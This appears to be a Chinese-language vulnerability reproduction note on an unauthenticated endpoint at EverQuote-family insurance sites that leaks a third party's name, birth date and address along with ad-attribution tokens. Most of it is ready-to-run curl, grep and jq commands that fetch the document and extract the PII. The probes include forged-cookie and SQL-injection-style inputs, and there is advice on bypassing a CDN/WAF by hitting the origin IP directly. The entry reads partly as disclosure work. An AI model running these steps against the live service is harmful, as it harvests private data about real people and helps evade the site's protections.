# EverQuote 系前端 GET /api/arrivals 匿名固定文档泄露（第三方 PII + 广告归因令牌）

## 0. 前置
- 目标为 EverQuote 系保险比价前端（Next.js / OpenNext，响应头 `x-opennext: 1`、`x-cache: Miss from cloudfront`）。
- 无需账号 / Cookie / JWT / Query 参数；公网可达即可。
- 本机有系统代理时一律 `--noproxy '*'`（否则请求会被拉回代理/WAF，或命中错误缓存）。
- 同一应用存在第二个等价入口：`/next/api/arrivals`（Next.js buildManifest 中的 rewrite `/next/api/:path* → /api/:path*`），返回逐字节相同文档。

## 1. 匿名基线（只取一份，避免反复拉取第三方 PII）

```bash
TARGET_HOST="<前端主机>"     # 例：car-insurance.<brand>.com
curl -sS --noproxy '*' -D hdr.txt -o body.json "https://${TARGET_HOST}/api/arrivals"
wc -c body.json; md5sum body.json
```

期望（本例实测量级）：

```
HTTP/2 200
content-type: application/json
x-cache: Miss from cloudfront
x-opennext: 1
# 无 Set-Cookie
# body = 25616 字节, md5 = f324ddd18698347033d90a5af4587ecc
```

等价入口（判据：同 200 / 同字节数 / 同 md5）：

```bash
curl -sS --noproxy '*' -D hdr2.txt -o body2.json "https://${TARGET_HOST}/next/api/arrivals"
wc -c body2.json; md5sum body.json body2.json
```

## 2. 在响应里定位敏感字段

文档结构（Everquote lead-match）：

```
{
  "eq_lead_uuid": "<uuid>",
  "LeadTimestamp": <unix ts>,
  "AssignedMatches": [
    { "SCClickToken": "...", "SCRequestToken": "...", "SCListingToken": "...",
      "RedirectURL": "https://<ad-host>/...?firstName%3D...%26lastName%3D...",
      "CallbackURL": "..." },
    ... 共 8 条 ...
  ]
}
```

PII 以 URL 编码形式内嵌在广告 `RedirectURL` 里，grep 即可（字段名固定，值按需脱敏）：

```bash
grep -oE 'firstName%3D[^%&]*|lastName%3D[^%&]*|dateOfBirth%3D[0-9-]+|street1%3D[^%&]*|city%3D[^%&]*|state%3D[A-Z]{2}|zip%3D[0-9]+' body.json
# 本例命中：firstName%3D<名> lastName%3D<姓> dateOfBirth%3D1963-06-28
#           street1%3D<门牌号> city%3D<城市> state%3DCA zip%3D<邮编>
```

归因令牌 / 线索标识：

```bash
jq -r '.AssignedMatches[]? | [.SCClickToken,.SCRequestToken,.SCListingToken,.CallbackURL] | @tsv' body.json
jq -r '[.eq_lead_uuid,.LeadTimestamp] | @tsv' body.json
grep -c SCClickToken body.json      # 本例 8
```

## 3. 决定性判据：响应与身份/参数完全无关

同一 URL 做多组变体，取 body md5 比对（本例全部为 `f324ddd18698347033d90a5af4587ecc` / 25616 字节）：

```bash
U="https://${TARGET_HOST}/api/arrivals"
curl -sS --noproxy '*' "$U" -o v1                                   # 无 Cookie
curl -sS --noproxy '*' -b "session.uuid=<合法匿名JWT>" "$U" -o v2    # 合法匿名会话
curl -sS --noproxy '*' -b "session.uuid=eyJhbGciOiJIUzI1NiJ9.garbage.sig" "$U" -o v3
curl -sS --noproxy '*' "$U?vertical=auto%27%20and%20%271%27%3D%271" -o v4
curl -sS --noproxy '*' "$U?vertical=auto%27%20and%20%271%27%3D%272" -o v5
md5sum v1 v2 v3 v4 v5
```

全部一致 ⇒ 排除“按会话下发本人数据”的正常业务解释，成立的是“固定文档对任意互联网访问者暴露”。
再对 `/next/api/arrivals` 取一发，md5 亦须相同（证明是同一处理器的 rewrite，而非另一份数据）。

## 4. 定级与处置口径
- 泄露内容：第三方姓名、出生日期、街道地址、城市、州、邮编 + 8 条广告点击/回调归因令牌 + lead uuid。
- 影响面：PII 非预期公开（合规问题为主）；归因令牌可用于广告归因污染/作弊素材，不等同于命令执行或数据库读写。
- 取证纪律：单发一份带响应头留档即可，不要批量/高频拉取。

## 5. 与同系其它条目的边界
- kb id 695 / 703：`ocelot.services.*` 网关的 **POST** `/api/arrivals` 是写入面（匿名 JWT 可伪造 visitor 归属），其 `GET /api/sessions/{uuid}` 读取面为 403。
- 本条是**前端主机**上的 **GET** `/api/arrivals`（含 `/next/api/arrivals` rewrite）固定文档泄露，属不同主机、不同路由行为，不可互相替代。

## 6. 失败常见原因
- `403` + HTML challenge：域名在 CDN/WAF 后且有挑战 → 走正常 CDN 路径，或按已知源站 IP `--resolve` + Host 直连并 `--noproxy '*'`。
- `200` 但返回 SPA 的 HTML（非 JSON）：打到了 fallback 路由，该环境未部署此 API route。
- `404` / 空 body：该主机不是这条链的前端载体，换子域/环境。
